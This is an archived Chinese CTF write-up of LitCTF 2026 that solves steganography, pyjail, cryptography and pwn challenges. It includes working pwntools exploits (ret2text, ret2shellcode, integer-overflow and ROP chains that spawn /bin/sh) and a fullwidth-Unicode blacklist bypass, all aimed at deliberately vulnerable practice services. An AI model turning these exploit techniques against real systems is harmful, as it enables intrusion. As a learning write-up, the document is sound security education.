---
title: LitCTF 2026
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/LitCTF2026
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Aristore 的个人博客，记录 CTF、渗透测试、数字取证、应急响应与独立开发中的学习、实践和思考。
license: 版权归原作者所有
content_hash: sha256:4f07e39b49342791d7d80f0475e54c0bd832822c88fd6364f12216c5a5c8bfc3
---

> **原文标题**：LitCTF 2026
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/LitCTF2026>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Misc

## lit_lsb_base64

### Challenge

> 组委会发来一张花花绿绿的 PNG，标题里写着三个字母：**LSB**。这和「崂山煲」可没关系——它指的是 **最低有效位（Least Significant Bit）** 隐写。

### Solution

用 zsteg 分析

![LitCTF2026-1](./images/01.webp)

解 base64

![LitCTF2026-2](./images/02.webp)

### FLAG

flag

```
🚩LitCTF{lsb_1s_fun_w1th_b4s3_64}
```

## lit_rush_qr

### Challenge

> 附件里有一个「闪得很快」的 GIF。有人说自己好像瞥见了 **二维码** 的一角，但怎么也扫不出来……

### Solution

先动图分解帧拿到残缺的二维码

![LitCTF2026-3](./images/03.webp)

然后补全两个定位角

![LitCTF2026-4](./images/04.webp)

最后扫码即可

### FLAG

flag

```
🚩LitCTF{qr_h1gh_3rr_c0r_r3c0v3ry}
```

## lit_sstv

### Challenge

> 你收到一段奇怪的 **WAV**：听起来像老式调制解调器或短波噪声。它其实不是「坏掉的音频」，而是一种把 **图片编码进声音** 的协议——**SSTV（慢扫描电视）**。

### Solution

SSTV，找了个在线网站解 [Online SSTV Decoder - Decode Slow Scan Television Audio to Images](https://sstv-decoder.mathieurenaud.fr/)

![LitCTF2026-5](./images/05.webp)

### FLAG

flag

```
🚩LitCTF{sstv_p4t13nc3}
```

## lit_welcome

### Challenge

> 组委会给你发了一张「欢迎」图片，说 flag 就在图里——可你一眼望去好像只有几行普普通通的欢迎语？

### Solution

LSB隐写，用 StegSolve 打开图片后在 Red Plane 0 发现 flag

![LitCTF2026-6](./images/06.webp)

### FLAG

flag

```
🚩LitCTF{w3lc0m3_t0_m1sc_w0rld}
```

## lit_pyjail_reader

### Challenge

> ez_jail

python

```python
1#!/usr/bin/env python3
2"""LitCTF — 入门 Pyjail：验证码 + 按指引两次只读文件（无 RCE）。"""
3
4import secrets
5import socket
6import string
7import threading
8
9HOST = "0.0.0.0"
10PORT = 9999
11MAX_QUEUED = 64
12MAX_LINE = 512
13MAX_FILE = 4096
14
15
16def recv_line(conn: socket.socket) -> str:
17    data = bytearray()
18    while len(data) < MAX_LINE:
19        chunk = conn.recv(1)
20        if not chunk:
21            break
22        if chunk == b"\n":
23            break
24        data += chunk
25    return data.decode("utf-8", errors="replace").strip()
26
27
28def safe_read(path: str) -> str:
29    p = path.strip()
30    if not p or p.startswith("-") or "\x00" in p:
31        raise ValueError("invalid path")
32    with open(p, "r", errors="replace") as f:
33        return f.read(MAX_FILE)
34
35
36def handle(conn: socket.socket) -> None:
37    try:
38        conn.settimeout(120)
39        alphabet = string.ascii_uppercase
40        challenge = "".join(secrets.choice(alphabet) for _ in range(8))
41        conn.sendall(
42            f"Please enter the reverse of '{challenge}' to continue: ".encode()
43        )
44        ans = recv_line(conn)
45        if ans != challenge[::-1]:
46            conn.sendall(b"Wrong reverse string. Bye.\n")
47            return
48        conn.sendall(
49            b"Good.\n"
50            b"Step 1: read /app/where_is_flag.txt (it contains the flag path).\n"
51            b"Step 2: read that path.\n"
52            b"File path (1/2): "
53        )
54        p1 = recv_line(conn)
55        try:
56            c1 = safe_read(p1)
57        except Exception as e:
58            conn.sendall(f"Error: {e}\n".encode(errors="replace"))
59            return
60        conn.sendall(b"--- begin ---\n")
61        conn.sendall(c1.encode(errors="replace"))
62        conn.sendall(b"\n--- end ---\nFile path (2/2): ")
63        p2 = recv_line(conn)
64        try:
65            c2 = safe_read(p2)
66        except Exception as e:
67            conn.sendall(f"Error: {e}\n".encode(errors="replace"))
68            return
69        conn.sendall(c2.encode(errors="replace"))
70        conn.sendall(b"\n")
71    finally:
72        conn.close()
73
74
75def main() -> None:
76    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
77    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
78    srv.bind((HOST, PORT))
79    srv.listen(MAX_QUEUED)
80    while True:
81        client, _ = srv.accept()
82        threading.Thread(target=handle, args=(client,), daemon=True).start()
83
84
85if __name__ == "__main__":
86    main()
```

### Solution

和 pyjail 好像没多大关系，这题甚至不需要看题，这题 nc 连上之后照做就输出 flag 了
第一步是将提供的字符串反转后输入
第二步输入 `/app/where_is_flag.txt` 获取 flag 的位置
第三步输入刚刚获取到的 flag 的位置就拿到 flag 了

![LitCTF2026-7](./images/07.webp)

### FLAG

flag

```
🚩flag{gklntftv-iqga-4bn-8xmq-c1wd3r5u3xb3f}
```

## lit_pyjail_unicode

### Challenge

> ezjail_2

python

```python
1#!/usr/bin/env python3
2"""LitCTF — Unicode 标识符绕过：过滤检查原始源码字符串，解释器仍接受全角等价标识符。"""
3
4import re
5import socket
6import threading
7
8HOST = "0.0.0.0"
9PORT = 9999
10MAX_QUEUED = 64
11MAX_LINE = 240
12
13# 仅检查「你键入的文本」：ASCII 关键字用词边界，避免匹配到 important 等
14BANNED = re.compile(
15    r"\bimport\b|\bexec\b|\beval\b|\bopen\b|\bcompile\b|\bglobals\b|\blocals\b|__|"
16    r"\bgetattr\b|\bsetattr\b|\bdelattr\b|\bvars\b|\bbreakpoint\b|\binput\b|"
17    r"\bsubprocess\b|\bpty\b|os\.|sys\.|\bposix\b",
18    re.IGNORECASE,
19)
20
21
22def banned(raw: str) -> bool:
23    if "\\u" in raw or "\\U" in raw or "\\x" in raw:
24        return True
25    return BANNED.search(raw) is not None
26
27
28def handle(conn: socket.socket) -> None:
29    try:
30        conn.settimeout(60)
31        conn.sendall(
32            b"=== LitCTF pyjail unicode ===\n"
33            b"Send ONE line of Python. It will be eval() with full __builtins__.\n"
34            b"ASCII blacklist applies to your *source text* (see attachment jail.py).\n"
35            b"Goal: read /flag and get its str content.\n> "
36        )
37        raw = bytearray()
38        while len(raw) < MAX_LINE:
39            ch = conn.recv(1)
40            if not ch:
41                break
42            if ch == b"\n":
43                break
44            raw += ch
45        line = raw.decode("utf-8", errors="replace").strip()
46        if not line:
47            conn.sendall(b"empty\n")
48            return
49        if banned(line):
50            conn.sendall(b"disallowed pattern in source\n")
51            return
52        try:
53            out = eval(line, {"__builtins__": __builtins__})
54            conn.sendall(repr(out).encode(errors="replace") + b"\n")
55        except Exception as e:
56            conn.sendall(f"{type(e).__name__}: {e}\n".encode(errors="replace"))
57    finally:
58        conn.close()
59
60
61def main() -> None:
62    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
63    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
64    srv.bind((HOST, PORT))
65    srv.listen(MAX_QUEUED)
66    while True:
67        c, _ = srv.accept()
68        threading.Thread(target=handle, args=(c,), daemon=True).start()
69
70
71if __name__ == "__main__":
72    main()
```

### Solution

Unicode 标识符绕过，核心思路是：黑名单正则只检查原始源码文本，而 Python 在解析标识符时会做 NFKC 规范化，全角英文字母会被规范化为半角 ASCII，因此使用全角字符拼出被禁的关键字即可。

先看看黑名单：

python

```python
1BANNED = re.compile(
2    r"\bimport\b|\bexec\b|\beval\b|\bopen\b|\bcompile\b|\bglobals\b|\blocals\b|__|"
3    r"\bgetattr\b|\bsetattr\b|\bdelattr\b|\bvars\b|\bbreakpoint\b|\binput\b|"
4    r"\bsubprocess\b|\bpty\b|os\.|sys\.|\bposix\b",
5    re.IGNORECASE,
6)
```

把 `open` 写成全角形式 `ｏｐｅｎ`（U+FF4F, U+FF50, U+FF45, U+FF4E）直接读 flag 就好了，payload：

python

```python
1ｏｐｅｎ('/flag').read()
```

![LitCTF2026-8](./images/08.webp)

### FLAG

flag

```
🚩flag{snaixx1k-rcxk-4zu-8w4x-059oj7216m1va}
```

# Crypto

## lit_xor_two_story

### Challenge

> 某同学用 **同一串随机密钥流** `k` 对两条长度均为 **40 字节**的明文做异或「流密码」加密，却忘记了一次一密的基本要求：**密钥绝不能复用**。

python

```python
1#!/usr/bin/env python3
2"""
3LitCTF2026 — One-time pad reused for two messages (40 bytes each).
4
5Players receive output.txt and README; they do not receive secret.py.
6"""
7from __future__ import annotations
8
9import argparse
10import os
11from pathlib import Path
12
13try:
14    from secret import M1_FLAG
15except ImportError:
16    raise SystemExit(
17        "secret.py (organizer) is required to generate ciphertext; "
18        "players work from output.txt only."
19    )
20
21# Public second message — duplicated in README for contestants.
22M2_KNOWN = b"litctf2026_xor_keystream_reuse_40bytes!!"
23
24assert len(M1_FLAG) == len(M2_KNOWN) == 40
25
26
27def xor_bytes(a: bytes, b: bytes) -> bytes:
28    return bytes(x ^ y for x, y in zip(a, b))
29
30
31def main() -> None:
32    parser = argparse.ArgumentParser()
33    parser.add_argument(
34        "--write",
35        type=Path,
36        help="Write hex lines to file.",
37    )
38    args = parser.parse_args()
39
40    n = len(M1_FLAG)
41    k = os.urandom(n)
42    c1 = xor_bytes(M1_FLAG, k)
43    c2 = xor_bytes(M2_KNOWN, k)
44
45    lines = [
46        f"c1 = {c1.hex()}",
47        f"c2 = {c2.hex()}",
48        f"len = {n}",
49    ]
50    text = "\n".join(lines) + "\n"
51    print(text, end="")
52    if args.write:
53        args.write.write_text(text, encoding="utf-8")
54
55
56if __name__ == "__main__":
57    main()
58
59# c1 = 5f70a847ce12759e156e3cad1aa9530a119386a02ffc1c31bf14ab7a0a82ccc108f8476f75c98a28
60# c2 = 5f70a847ce123cc153283ca710ae7f042b8490a238eb2228970fad6a2694f2985dc5557e69e5f474
61# len = 40
```

### Solution

一次一密，但是密钥 k 被重复使用

如果同一个密钥  加密了两条不同的消息  和 ：

那么将两个密文异或：

因此如果已知其中一条明文（这题是已知 ）就能直接恢复另一条：

解题脚本：

python

```python
1c1 = bytes.fromhex("5f70a847ce12759e156e3cad1aa9530a119386a02ffc1c31bf14ab7a0a82ccc108f8476f75c98a28")
2c2 = bytes.fromhex("5f70a847ce123cc153283ca710ae7f042b8490a238eb2228970fad6a2694f2985dc5557e69e5f474")
3
4M2_KNOWN = b"litctf2026_xor_keystream_reuse_40bytes!!"
5
6xor_c1c2 = bytes(a ^ b for a, b in zip(c1, c2))
7
8flag = bytes(a ^ b for a, b in zip(xor_c1c2, M2_KNOWN))
9print(flag.decode())
```

### FLAG

flag

```
🚩litctf{otp_reuse_never_twice_same_key__}
```

## lit_elgamal_handshake

### Challenge

> 服务端打印了 ElGamal 私钥 x，这是一次典型的「调试产物泄露」。

python

```python
1#!/usr/bin/env python3
2"""
3LitCTF2026 — ElGamal handshake (story)
4Someone left debug logging on; the private exponent x was printed alongside ciphertext.
5"""
6from __future__ import annotations
7
8import argparse
9from pathlib import Path
10from random import randrange
11
12from Crypto.Util.number import bytes_to_long, getPrime, getRandomRange
13
14try:
15    from secret import FLAG
16except ImportError as e:
17    raise SystemExit("secret.py (FLAG) is required to encrypt.") from e
18
19
20def generate_elgamal_keypair(bits: int = 512) -> tuple[int, int, int, int]:
21    p = getPrime(bits)
22    for _ in range(1000):
23        g = getRandomRange(2, min(6, p - 1))
24        if pow(g, (p - 1) // 2, p) != 1:
25            break
26    else:
27        raise RuntimeError("could not find suitable g")
28    x = randrange(2, p - 1)
29    y = pow(g, x, p)
30    return p, g, y, x
31
32
33def main() -> None:
34    parser = argparse.ArgumentParser()
35    parser.add_argument(
36        "--write",
37        type=Path,
38        help="Write captured output to this file (for organizers).",
39    )
40    args = parser.parse_args()
41
42    p, g, y, x = generate_elgamal_keypair(bits=512)
43    k = randrange(1, p - 2)
44    m = bytes_to_long(FLAG)
45    if m >= p:
46        raise ValueError("flag too large for chosen p — shorten FLAG")
47
48    c1 = pow(g, k, p)
49    c2 = (m * pow(y, k, p)) % p
50
51    lines = [
52        "=== Public key (p, g, y) ===",
53        f"p = {p}",
54        f"g = {g}",
55        f"y = {y}",
56        "",
57        "=== Ciphertext (c1, c2) ===",
58        f"c1 = {c1}",
59        f"c2 = {c2}",
60        "",
61        "# [DEBUG] prod accidentally logged the long-term secret:",
62        f"x = {x}",
63    ]
64    text = "\n".join(lines) + "\n"
65    print(text, end="")
66    if args.write:
67        args.write.write_text(text, encoding="utf-8")
68
69
70if __name__ == "__main__":
71    main()
72
73# === Public key (p, g, y) ===
74# p = 9000784855376359808051354825193962042770028561343848432778443672755982397391267124312572697249531643069409873722736348916207732622884411596948807031140651
75# g = 3
76# y = 269130883529708333054320571854006406481346665463416017026083074488011546059928157925990665431751017523964760326934454181952822744463714981243407307134357
77
78# === Ciphertext (c1, c2) ===
79# c1 = 5245857426274383693193378669425243235151460522527004924092730024427525619244222247576829782077334810173274945751493387545849499010408499951268967774043627
80# c2 = 6059939492718262451327758167005534191200936922719178843825888167191062504030471358635203794720371216217447404436172970111033824674731063386612549785069654
81
82# # [DEBUG] prod accidentally logged the long-term secret:
83# x = 633366293219022684108628483753423657477324253833657141033762971761747669344649667887002347907882241246119223126492863291886751205505360049793728851371884
```

### Solution

ElGamal 在加密过程中泄露了私钥 ，直接用私钥解密密文。

ElGamal 的解密公式是：

即：

解题脚本：

python

```python
1from Crypto.Util.number import long_to_bytes
2
3p = 9000784855376359808051354825193962042770028561343848432778443672755982397391267124312572697249531643069409873722736348916207732622884411596948807031140651
4g = 3
5y = 269130883529708333054320571854006406481346665463416017026083074488011546059928157925990665431751017523964760326934454181952822744463714981243407307134357
6
7c1 = 5245857426274383693193378669425243235151460522527004924092730024427525619244222247576829782077334810173274945751493387545849499010408499951268967774043627
8c2 = 6059939492718262451327758167005534191200936922719178843825888167191062504030471358635203794720371216217447404436172970111033824674731063386612549785069654
9
10x = 633366293219022684108628483753423657477324253833657141033762971761747669344649667887002347907882241246119223126492863291886751205505360049793728851371884
11
12s = pow(c1, x, p)
13s_inv = pow(s, p - 2, p)
14m = (c2 * s_inv) % p
15flag = long_to_bytes(m)
16print(flag.decode())
```

### FLAG

flag

```
🚩litctf{elgamal_leak_makes_happy_decrypt}
```

## lit_rsa_neighbor

### Challenge

> 密钥生成脚本选了一个随机素数 p，然后对 p 连续调用多次「下一个素数」，得到 q，再令 (n=pq)。直觉上 (p) 与 (q) 仍然相差不大——这会让 费马分解 在普通笔记本上也可行。

python

```python
1#!/usr/bin/env python3
2"""
3LitCTF2026 — RSA where q is 'far' along the prime line but still close enough to p for Fermat.
4"""
5from __future__ import annotations
6
7import argparse
8from pathlib import Path
9
10import gmpy2
11from Crypto.Util.number import bytes_to_long, getPrime
12
13try:
14    from secret import FLAG, NEXT_PRIME_STEPS
15except ImportError as e:
16    raise SystemExit(
17        "secret.py is required to generate output (FLAG, NEXT_PRIME_STEPS)."
18    ) from e
19
20E = 65537
21
22
23def main() -> None:
24    parser = argparse.ArgumentParser()
25    parser.add_argument(
26        "--write",
27        type=Path,
28        help="Write n, c to this file.",
29    )
30    args = parser.parse_args()
31
32    p = getPrime(512)
33    q = p
34    for _ in range(NEXT_PRIME_STEPS):
35        q = int(gmpy2.next_prime(q))
36
37    n = p * q
38    m = bytes_to_long(FLAG)
39    if m >= n:
40        raise ValueError("flag too large for n")
41
42    c = pow(m, E, n)
43
44    lines_players = [f"{n = }", f"{c = }", f"e = {E}"]
45    text = "\n".join(lines_players) + "\n"
46    print(text, end="")
47    if args.write:
48        args.write.write_text(text, encoding="utf-8")
49
50
51if __name__ == "__main__":
52    main()
53
54# n = 139637440016232025690294457609899605991056011052010466558411851317943636600860419882966079629826706361935550982744312593243181819999590825159611186779613601241742349986440676188542381451066058816661317621009248513651083772907520139375108426466691332559612971244160246310746215067136490772061317571744230078911
55# c = 81172369642931859390486697024961350889751244109623802937988620847486863147682579984823958801948701482096140632580173113959531836503723522945335985723867818778699337807630592078265626995722998378992215523352858561923474395550395284015986525513984910021995657780411466237306614109262460764382539311725297619429
56# e = 65537
```

### Solution

python

```python
1p = getPrime(512)
2q = p
3for _ in range(NEXT_PRIME_STEPS):
4    q = int(gmpy2.next_prime(q))
```

这表明：

- `p` 是一个 512 位的素数。
- `q` 从 `p` 开始，连续取 `NEXT_PRIME_STEPS` 次“下一个素数”。

因此 `q = next_prime(...(next_prime(p))...)`，也就是 `q` 只比 `p` 大一点点。

当 `p` 和 `q` 很接近时，`n = p * q` 可以用费马分解法快速分解。

如果 `n = p * q` 且 `p` 与 `q` 接近，那么存在整数 `a` 和 `b` 使得：

其中：

费马分解法就是从 `a = ceil(sqrt(n))` 开始，不断检查 `a^2 - n` 是否为完全平方数。如果 `b^2 = a^2 - n` 是完全平方，那么：

解题脚本：

python

```python
1import gmpy2
2from Crypto.Util.number import long_to_bytes
3
4n = 139637440016232025690294457609899605991056011052010466558411851317943636600860419882966079629826706361935550982744312593243181819999590825159611186779613601241742349986440676188542381451066058816661317621009248513651083772907520139375108426466691332559612971244160246310746215067136490772061317571744230078911
5c = 81172369642931859390486697024961350889751244109623802937988620847486863147682579984823958801948701482096140632580173113959531836503723522945335985723867818778699337807630592078265626995722998378992215523352858561923474395550395284015986525513984910021995657780411466237306614109262460764382539311725297619429
6e = 65537
7
8# Fermat factorization
9a = gmpy2.isqrt(n)
10if a * a < n:
11    a += 1
12
13while True:
14    b2 = a * a - n
15    b, is_square = gmpy2.iroot(b2, 2)
16    if is_square:
17        p = int(a - b)
18        q = int(a + b)
19        break
20    a += 1
21
22print("p =", p)
23print("q =", q)
24assert p * q == n
25
26# RSA decrypt
27phi = (p - 1) * (q - 1)
28d = gmpy2.invert(e, phi)
29m = pow(c, d, n)
30flag = long_to_bytes(m)
31print(flag.decode())
```

### FLAG

flag

```
🚩litctf{rsa_fermat_finds_close_primes}
```

## lit_tiny_key_aes

### Challenge

> 运维政策规定 AES-128-ECB 密钥的前 **13 个字节**固定为可读前缀 `LitCTF2026!!!`，只有末尾 **3 个字节**由终端随机生成。密钥空间过小，不适合对抗离线枚举。

python

```python
1#!/usr/bin/env python3
2"""
3LitCTF2026 — AES-128-ECB with a mostly fixed key (weak operational policy).
4"""
5from __future__ import annotations
6
7import argparse
8from pathlib import Path
9
10from Crypto.Cipher import AES
11from Crypto.Util.Padding import pad
12
13try:
14    from secret import FLAG, UNKNOWN_KEY_SUFFIX
15except ImportError as e:
16    raise SystemExit(
17        "secret.py is required to generate ciphertext (contains FLAG and key suffix)."
18    ) from e
19
20KEY_PREFIX = b"LitCTF2026!!!"  # 13 bytes; 3 bytes brute-forced
21assert len(KEY_PREFIX) + len(UNKNOWN_KEY_SUFFIX) == 16
22
23
24def encrypt_aes_ecb_pkcs7(plaintext: bytes, key: bytes) -> bytes:
25    cipher = AES.new(key, AES.MODE_ECB)
26    return cipher.encrypt(pad(plaintext, AES.block_size))
27
28
29def main() -> None:
30    parser = argparse.ArgumentParser()
31    parser.add_argument(
32        "--write",
33        type=Path,
34        help="Write ciphertext hex to this file.",
35    )
36    args = parser.parse_args()
37
38    key = KEY_PREFIX + UNKNOWN_KEY_SUFFIX
39    c = encrypt_aes_ecb_pkcs7(FLAG, key)
40    line = f"c = {c!r}\n"
41    print(line, end="")
42    if args.write:
43        args.write.write_text(line, encoding="utf-8")
44
45
46if __name__ == "__main__":
47    main()
48
49# c = b"\x0c\xdb'`\xc91\xf7\x05\x91+\x0fM\xed\xbc\x9b\xf1\xd8D\xcd\xfd\x0c\xb9\xb6\xb2J<\x86\x19\x06K\xb3\xa2\xa4\x18\x87<v\xac\x1bbu#\xaa\xb5I\x7f\xd8\xd3"
```

### Solution

从代码可以看出密钥前缀 `b"LitCTF2026!!!"` 是13字节，密钥后缀 `UNKNOWN_KEY_SUFFIX` 是3字节（因为总密钥长度是16字节），加密模式是 AES-128-ECB，填充方式是 PKCS#7

直接暴力破解3字节密钥后缀即可

解题脚本：

python

```python
1from Crypto.Cipher import AES
2from Crypto.Util.Padding import unpad
3import itertools
4
5c = b"\x0c\xdb'`\xc91\xf7\x05\x91+\x0fM\xed\xbc\x9b\xf1\xd8D\xcd\xfd\x0c\xb9\xb6\xb2J<\x86\x19\x06K\xb3\xa2\xa4\x18\x87<v\xac\x1bbu#\xaa\xb5I\x7f\xd8\xd3"
6
7KEY_PREFIX = b"LitCTF2026!!!"
8
9def try_decrypt(key_suffix):
10    key = KEY_PREFIX + key_suffix
11    cipher = AES.new(key, AES.MODE_ECB)
12    try:
13        plaintext = unpad(cipher.decrypt(c), AES.block_size)
14        if all(32 <= b <= 126 or b == 10 for b in plaintext):
15            return plaintext
16    except:
17        pass
18    return None
19
20for i, key_suffix in enumerate(itertools.product(range(256), repeat=3)):
21    key_suffix = bytes(key_suffix)
22    result = try_decrypt(key_suffix)
23
24    if result:
25        print(f"密钥后缀: {key_suffix.hex()}")
26        print(f"{result.decode()}")
27        break
```

### FLAG

flag

```
🚩litctf{aes_tiny_brut3_for_the_win!}
```

# Pwn

## lit_ret2text32

### Challenge

> 欢迎来到 Pwn 的世界！这是一道最基础的32位栈溢出题目。
> 程序里藏着一扇后门，只要你能让程序”走错一步”，它就会为你打开 shell 之门。

### Solution

直接看源码 `main.c`，结构非常清晰：`vuln()` 里声明了 48 字节的 `buf`，但 `read(0, buf, 0x200)` 能写 0x200 字节，典型的栈溢出。同时 `backdoor()` 函数里直接调了 `system("/bin/sh")`，目标很明确——覆盖返回地址跳到 `backdoor`。

查一下二进制属性和 `backdoor` 地址：

bash

```bash
1$ file ret2text32
2ret2text32: ELF 32-bit LSB executable, Intel i386, ..., not stripped
3
4$ objdump -d ret2text32 | grep '<backdoor>'
508049213 <backdoor>:
```

无 PIE，无 canary，`backdoor` 地址固定为 `0x08049213`。

接下来确认偏移。反汇编 `vuln`：

bash

```bash
1$ objdump -d ret2text32 | grep -A30 '<vuln>'
2 804927c:   8d 45 c8      lea    -0x38(%ebp),%eax   ; buf 起始地址
3 804927f:   50            push   %eax
4 8049280:   6a 00         push   $0x0
5 8049282:   e8 c9 fd ff ff   call   8049050 <read@plt>
```

`buf` 位于 `ebp - 0x38`，即距 `ebp` 56 字节。加上 `ebp` 上方 4 字节的 saved ebp，到返回地址的偏移为 **0x38 + 4 = 60 字节**。

构建 payload：60 个填充字符 + `backdoor` 地址（小端序）。exp 如下：

python

```python
1from pwn import *
2
3context.arch = 'i386'
4
5backdoor = 0x08049213
6offset = 0x38 + 4
7
8r = remote('challenge.cyclens.tech', 31169)
9
10payload = flat([
11    b'A' * offset,
12    p32(backdoor),
13])
14
15r.recvuntil(b'Input: ')
16r.sendline(payload)
17r.sendline(b'cat flag')
18r.interactive()
```

运行后得到 shell，`cat flag` 直接读出 flag。

### FLAG

flag

```
🚩flag{sx6medj5-rhra-4ue-83mn-ad7enob3e5pqq}
```

## lit_ret2shellcode

### Challenge

> 这是一个古老的工坊，工匠们在这里直接在栈上刻写代码。
> 传说栈上的墨迹还未干涸，代码就能直接运行。
> 你能在这块可执行的栈上写下属于你的咒语，并让它执行吗？

### Solution

看源码，`vuln()` 里有个 100 字节的 `buf`，但 `read(0, buf, 0x200)` 能读 0x200 字节，栈溢出。关键信息：程序会打印 `buf` 的地址，而且题目名是 ret2shellcode，暗示栈可执行。

用 `readelf` 确认栈权限：

bash

```bash
1$ readelf -l ret2shellcode | grep GNU_STACK
2  GNU_STACK      0x0 ... RWE    0x10
```

栈有 RWE 权限，可以直接放 shellcode。

反汇编看 `vuln` 确认偏移：

bash

```bash
1$ objdump -d ret2shellcode | grep -A30 '<vuln>'
2  4011ce:   48 8d 45 90      lea    -0x70(%rbp),%rax   ; buf 起始
3  401201:   ba 00 02 00 00   mov    $0x200,%edx         ; 读取 0x200 字节
4  401206:   48 89 c6         mov    %rax,%rsi
5  401209:   bf 00 00 00 00   mov    $0x0,%edi
6  40120e:   e8 3d fe ff ff   call   401050 <read@plt>
```

`buf` 在 `rbp - 0x70`（112 字节），64 位下 saved rbp 占 8 字节，所以到返回地址的偏移是 0x70 + 8 = 120 字节。

攻击思路：读程序泄露的 `buf` 地址 → 在 `buf` 位置放 shellcode → 覆盖返回地址为 `buf` 地址。

python

```python
1from pwn import *
2
3context.arch = 'amd64'
4
5r = remote('challenge.cyclens.tech', 30872)
6
7r.recvuntil(b'buf is at ')
8buf_addr = int(r.recvuntil(b'\n').strip(), 16)
9
10offset = 0x70 + 8
11shellcode = asm(shellcraft.sh())
12
13payload = flat([
14    shellcode,
15    b'A' * (offset - len(shellcode)),
16    p64(buf_addr),
17])
18
19r.recvuntil(b'Leave your mark on the stack: ')
20r.send(payload)
21r.sendline(b'cat flag*')
22r.interactive()
```

跑起来拿到 shell，`cat flag*` 出 flag。

### FLAG

flag

```
🚩flag{5p1uubjx-t4jp-4oc-80co-korlkzbrnzqun}
```

## lit_integer_overflow

### Challenge

> 程序说它会读取你指定长度的数据，但这个长度检查真的安全吗？
> 当数学的边界被打破，栈上的秘密就将暴露无遗。
> 听说程序里藏着一个神秘的后门，你能找到它吗？

### Solution

看源码，`read_data()` 里 `size` 是 `int`，检查范围 `0-63`，但 `read()` 的第三个参数被强转为 `unsigned int`。传一个负数进去，比如 `-1`，`(unsigned int)-1` 就变成了 `0xFFFFFFFF`，栈溢出随便写。

找后门地址和偏移：

bash

```bash
1$ objdump -d integer_overflow | grep '<backdoor>'
200000000004011d7 <backdoor>:
3
4$ objdump -d integer_overflow | grep -A30 '<read_data>'
5  401262:   48 8d 45 c0      lea    -0x40(%rbp),%rax   ; buf 起始
6  40126e:   e8 ed fd ff ff   call   401060 <read@plt>
```

`backdoor` 地址 `0x4011d7`。`buf` 在 `rbp - 0x40`，64 位下到返回地址偏移为 0x40 + 8 = 72 字节。

但 x86_64 下 `system()` 要求 16 字节栈对齐。我们通过溢出 `ret` 跳到 `backdoor`（而非正常 `call`），栈对齐会差 8 字节。找条 `ret` gadget 垫一下：

bash

```bash
1$ objdump -d integer_overflow | grep -E 'c3\s+ret'
2  40101a:   c3      ret
```

exp 如下：

python

```python
1from pwn import *
2
3context.arch = 'amd64'
4
5backdoor = 0x4011d7
6ret = 0x40101a
7offset = 0x40 + 8
8
9r = remote('challenge.cyclens.tech', 30192)
10
11r.recvuntil(b'(0-63): ')
12r.sendline(b'-1')
13r.recvuntil(b"Invalid size! But I'll still read it anyway...\n")
14
15payload = flat([
16    b'A' * offset,
17    p64(ret),       # 栈对齐
18    p64(backdoor),
19])
20
21r.send(payload)
22r.sendline(b'cat flag*')
23r.interactive()
```

### FLAG

flag

```
🚩flag{hecu34wx-qh90-4lg-8xm9-liuqg4mniwiyt}
```

## lit_ropchain

### Challenge

> 程序里的碎片散落一地，没有现成的钥匙能打开 shell 之门。
> 你需要像拼图大师一样，把一个个小小的代码碎片（gadgets）拼接起来，
> 先读取 “bin/sh” 到内存，再召唤 system 之力。

### Solution

看源码，这道题作者直接在里面嵌好了 gadget：`pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret`。栈不可执行，没有现成的后门函数，但 `system` 和 `read` 都在 PLT 里，BSS 段还有一个 0x100 字节的 `bss_buf`。经典的 64 位 ROP：先用 `read` 把 `"/bin/sh"` 写入 BSS，再调 `system(bss_buf)`。

找齐所有地址：

bash

```bash
1$ objdump -d ropchain | grep -E '<vuln>|<gadget_|<read@plt|<system@plt'
2  401166 gadget_pop_rdi:   pop rdi; ret
3  40116b gadget_pop_rsi:   pop rsi; ret
4  401170 gadget_pop_rdx:   pop rdx; ret
5  401040 system@plt
6  401060 read@plt
7
8$ readelf -s ropchain | grep bss_buf
9  403460 bss_buf
10
11$ objdump -d ropchain | grep -A10 '<vuln>:'
12  401210:   lea -0x40(%rbp),%rax   ; buf at rbp-0x40
```

偏移 0x40 + 8 = 72 字节。ROP 链分两段：第一段调 `read(0, bss_buf, 8)`，收到 `"/bin/sh\0"` 后自动续上第二段 `system(bss_buf)`。

python

```python
1from pwn import *
2
3pop_rdi = 0x401166
4pop_rsi = 0x40116b
5pop_rdx = 0x401170
6read_plt = 0x401060
7system_plt = 0x401040
8bss_buf = 0x403460
9offset = 0x40 + 8
10
11r = remote('challenge.cyclens.tech', 30589)
12r.recvuntil(b'Input: ')
13
14payload = flat([
15    b'A' * offset,
16    # read(0, bss_buf, 8)
17    p64(pop_rdi), p64(0),
18    p64(pop_rsi), p64(bss_buf),
19    p64(pop_rdx), p64(8),
20    p64(read_plt),
21    # system(bss_buf)
22    p64(pop_rdi), p64(bss_buf),
23    p64(system_plt),
24])
25
26r.send(payload)
27r.send(b'/bin/sh\x00')
28r.sendline(b'cat flag*')
29r.interactive()
```

`read` 返回后栈上正好接上 `pop rdi; bss_buf; system`，一路顺滑拿到 shell。

### FLAG

flag

```
🚩flag{32pqaimr-4jke-4nj-8igp-ymye2xrusranp}
```

## lit_ret2syscall32

### Challenge

> 这是一台32位的古老机器，没有 system()，没有 /bin/sh，连 libc 都沉默不语。
> 但每一个程序都能向内核祈祷——通过中断门 int 0x80。
> 你能唤醒这台机器最深层的系统调用之力吗？

### Solution

源码里嵌好了全套 gadget：`pop eax; ret`、`pop ebx; ret`、`pop ecx; pop ebx; ret`、`pop edx; ret`、`mov eax,(edx); ret`、`int 0x80`。还有一个可写的 `data_buf[0x100]`。栈不可执行（RW），典型的 32 位 ret2syscall。

找齐地址和偏移：

bash

```bash
1$ objdump -d ret2syscall32 | grep '<gadget_'
2080491a6 gadget_pop_eax:       pop %eax; ret
3080491ab gadget_pop_ebx:       pop %ebx; ret
